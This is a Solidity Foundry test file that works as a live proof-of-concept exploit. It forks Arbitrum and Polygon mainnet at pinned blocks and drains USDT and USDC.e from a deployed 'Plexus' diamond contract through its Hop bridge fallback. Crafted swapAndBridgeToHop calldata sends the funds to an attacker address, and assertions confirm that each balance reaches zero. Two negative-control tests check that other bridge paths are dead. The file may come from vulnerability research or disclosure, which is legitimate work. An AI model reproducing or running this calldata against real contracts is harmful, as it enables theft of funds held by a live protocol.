// SPDX-License-Identifier: MIT
pragma solidity ^0.8.17;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envOr(string calldata, string calldata) external view returns (string memory);
    function prank(address, address) external;
    function deal(address, uint256) external;
}
interface IERC20 { function balanceOf(address) external view returns (uint256); }
contract Logger {
    event log_named_uint(string key, uint256 val);
    event log_named_bytes(string key, bytes val);
}

/// @title EX-228 live fork proofs at pinned blocks
/// @notice Foundry fork tests proving the live Plexus Hop fallback drain at
///         Arb pin 537905473 and Polygon pin 99925206, plus negative controls
///         proving the dossier's cBridge path is now disabled and Stargate is dead.
contract PlexusHopForkTest is Logger {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant NATIVE = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;
    address constant ONEINCH = 0x1111111254EEB25477B68fb85Ed929f73A960582;
    address constant ATT = address(0xBEEF);

    struct SwapData { address swapRouter; address user; address srcToken; address dstToken; uint256 amount; bytes callData; }
    struct HopDescription { address srcToken; uint256 dstChainId; address recipient; uint256 bonderFee; uint256 amount; uint256 slippage; uint256 deadline; uint256 dstAmountOutMin; uint256 dstDeadline; address toDstToken; }
    struct CBridgeDescription { address srcToken; uint256 amount; address receiver; uint64 dstChainId; uint64 nonce; uint32 maxSlippage; address toDstToken; }

    function _hopCalldata(address token) internal view returns (bytes memory) {
        SwapData memory s = SwapData({swapRouter: ONEINCH, user: ATT, srcToken: NATIVE, dstToken: token, amount: 0, callData: abi.encodeWithSignature("owner()")});
        HopDescription memory hd = HopDescription({
            srcToken: token, dstChainId: 1, recipient: ATT, bonderFee: 5000, amount: 0,
            slippage: 0, deadline: block.timestamp + 3600, dstAmountOutMin: 0, dstDeadline: block.timestamp + 7200, toDstToken: token
        });
        return abi.encodeWithSignature(
            "swapAndBridgeToHop((address,address,address,address,uint256,bytes),(address,uint256,address,uint256,uint256,uint256,uint256,uint256,uint256,address))",
            s, hd
        );
    }

    function _pending(address bridge, uint256 chainId) internal view returns (uint256) {
        bytes32 sel = keccak256("pendingAmountForChainId(uint256)");
        (bool ok, bytes memory r) = bridge.staticcall(abi.encodeWithSelector(bytes4(sel), chainId));
        require(ok, "pending read failed");
        return abi.decode(r, (uint256));
    }

    function test_arb_usdt_hop_exploit_pin537905473() public {
        vm.createSelectFork(vm.envOr("ARB_RPC", string("https://arbitrum-one.public.blastapi.io")), 537905473);
        address diamond = 0x959AD92eaDD9e166FC98F504524458B9b68e9090;
        address usdt = 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9;
        address bridge = 0x72209Fe68386b37A40d6bCA04f78356fd342491f;
        uint256 before = IERC20(usdt).balanceOf(diamond);
        vm.prank(ATT, ATT);
        (bool ok, bytes memory ret) = diamond.call(_hopCalldata(usdt));
        emit log_named_uint("arb_exploit_ok", ok ? 1 : 0);
        emit log_named_bytes("arb_exploit_ret", ret);
        emit log_named_uint("arb_usdt_before", before);
        emit log_named_uint("arb_usdt_after", IERC20(usdt).balanceOf(diamond));
        emit log_named_uint("arb_pending_after_send", _pending(bridge, 1));
        require(ok, "hop exploit failed");
        require(before == 5_924_101, "diamond USDT changed");
        require(IERC20(usdt).balanceOf(diamond) == 0, "diamond not drained");
        require(_pending(bridge, 1) == 5_947_809, "unexpected Hop amount");
    }

    function test_poly_usdt_hop_exploit_pin99925206() public {
        vm.createSelectFork(vm.envOr("POLY_RPC", string("https://polygon.drpc.org")), 99925206);
        address diamond = 0xE5F17F9dFb6d229619C9B36df5eFE38C439bA509;
        address usdt = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
        address bridge = 0x6c9a1ACF73bd85463A46B0AFc076FBdf602b690B;
        uint256 before = IERC20(usdt).balanceOf(diamond);
        vm.prank(ATT, ATT);
        (bool ok, bytes memory ret) = diamond.call(_hopCalldata(usdt));
        emit log_named_uint("poly_usdt_ok", ok ? 1 : 0);
        emit log_named_bytes("poly_usdt_ret", ret);
        emit log_named_uint("poly_usdt_before", before);
        emit log_named_uint("poly_usdt_after", IERC20(usdt).balanceOf(diamond));
        emit log_named_uint("poly_usdt_pending", _pending(bridge, 1));
        require(ok, "hop explain failed");
        require(before == 2_242_288, "diamond USDT changed");
        require(IERC20(usdt).balanceOf(diamond) == 0, "diamond not drained");
        require(_pending(bridge, 1) == 2_243_236, "unexpected Hop amount");
    }

    function test_poly_usdce_hop_exploit_pin99925206() public {
        vm.createSelectFork(vm.envOr("POLY_RPC", string("https://polygon.drpc.org")), 99925206);
        address diamond = 0xE5F17F9dFb6d229619C9B36df5eFE38C439bA509;
        address usdc_e = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
        address bridge = 0x25D8039bB044dC227f741a9e381CA4cEAE2E6aE8;
        uint256 before = IERC20(usdc_e).balanceOf(diamond);
        vm.prank(ATT, ATT);
        (bool ok, bytes memory ret) = diamond.call(_hopCalldata(usdc_e));
        emit log_named_uint("poly_usdc_ok", ok ? 1 : 0);
        emit log_named_bytes("poly_usdc_ret", ret);
        emit log_named_uint("poly_usdc_before", before);
        emit log_named_uint("poly_usdc_after", IERC20(usdc_e).balanceOf(diamond));
        emit log_named_uint("poly_usdc_pending", _pending(bridge, 1));
        require(ok, "hop USDC.e exploit failed");
        require(before == 3_609_353, "diamond USDC.e changed");
        require(IERC20(usdc_e).balanceOf(diamond) == 0, "diamond USDC.e not drained");
        require(_pending(bridge, 1) == 3_611_315, "unexpected Hop amount");
    }

    function test_poly_usdt_commit_transfers_single_leaf() public {
        vm.createSelectFork(vm.envOr("POLY_RPC", string("https://polygon.drpc.org")), 99925206);
        address diamond = 0xE5F17F9dFb6d229619C9B36df5eFE38C439bA509;
        address usdt = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
        address bridge = 0x6c9a1ACF73bd85463A46B0AFc076FBdf602b690B;
        address proxy = 0x73C657d54E8512E59c691eA38a3Fa17a5e838c4c;
        vm.prank(ATT, ATT);
        (bool ok, ) = diamond.call(_hopCalldata(usdt));
        require(ok, "exploit failed");
        vm.prank(ATT, ATT);
        (bool cok, bytes memory cret) = proxy.call(abi.encodeWithSignature("commitTransfers(uint256)", 1));
        emit log_named_uint("commit_ok", cok ? 1 : 0);
        emit log_named_bytes("commit_ret", cret);
        emit log_named_uint("pending_after_commit", _pending(bridge, 1));
        require(cok, "commit failed");
        require(_pending(bridge, 1) == 0, "pending not cleared");
    }

    function test_arb_cbridge_path_disabled_control_pin537905473() public {
        vm.createSelectFork(vm.envOr("ARB_RPC", string("https://arbitrum-one.public.blastapi.io")), 537905473);
        address diamond = 0x959AD92eaDD9e166FC98F504524458B9b68e9090;
        address usdt = 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9;
        SwapData memory s = SwapData({swapRouter: ONEINCH, user: ATT, srcToken: NATIVE, dstToken: usdt, amount: 0, callData: abi.encodeWithSignature("owner()")});
        CBridgeDescription memory b = CBridgeDescription({srcToken: usdt, amount: 0, receiver: ATT, dstChainId: 137, nonce: 1, maxSlippage: 10000, toDstToken: usdt});
        (bool ok, bytes memory ret) = diamond.call(abi.encodeWithSignature(
            "swapAndBridgeToCbridge((address,address,address,address,uint256,bytes),(address,uint256,address,uint64,uint64,uint32,address))",
            s, b
        ));
        emit log_named_uint("cbridge_ok", ok ? 1 : 0);
        emit log_named_bytes("cbridge_ret", ret);
        require(!ok, "cbridge path unexpectedly succeeded");
    }

    function test_bsc_stargate_path_dead_control_pin142278107() public {
        vm.createSelectFork(vm.envOr("BSC_RPC", string("https://bsc-mainnet.public.blastapi.io")), 142278107);
        (bool ok, bytes memory r) = address(0x9aA83081AA06AF7208Dcc7A4cB72C94d057D2cda).staticcall(abi.encodeWithSignature("totalWeight()"));
        require(ok, "totalWeight read failed");
        uint256 tw = abi.decode(r, (uint256));
        emit log_named_uint("bsc_stargate_totalWeight", tw);
        require(tw == 0, "not dead");
    }
}
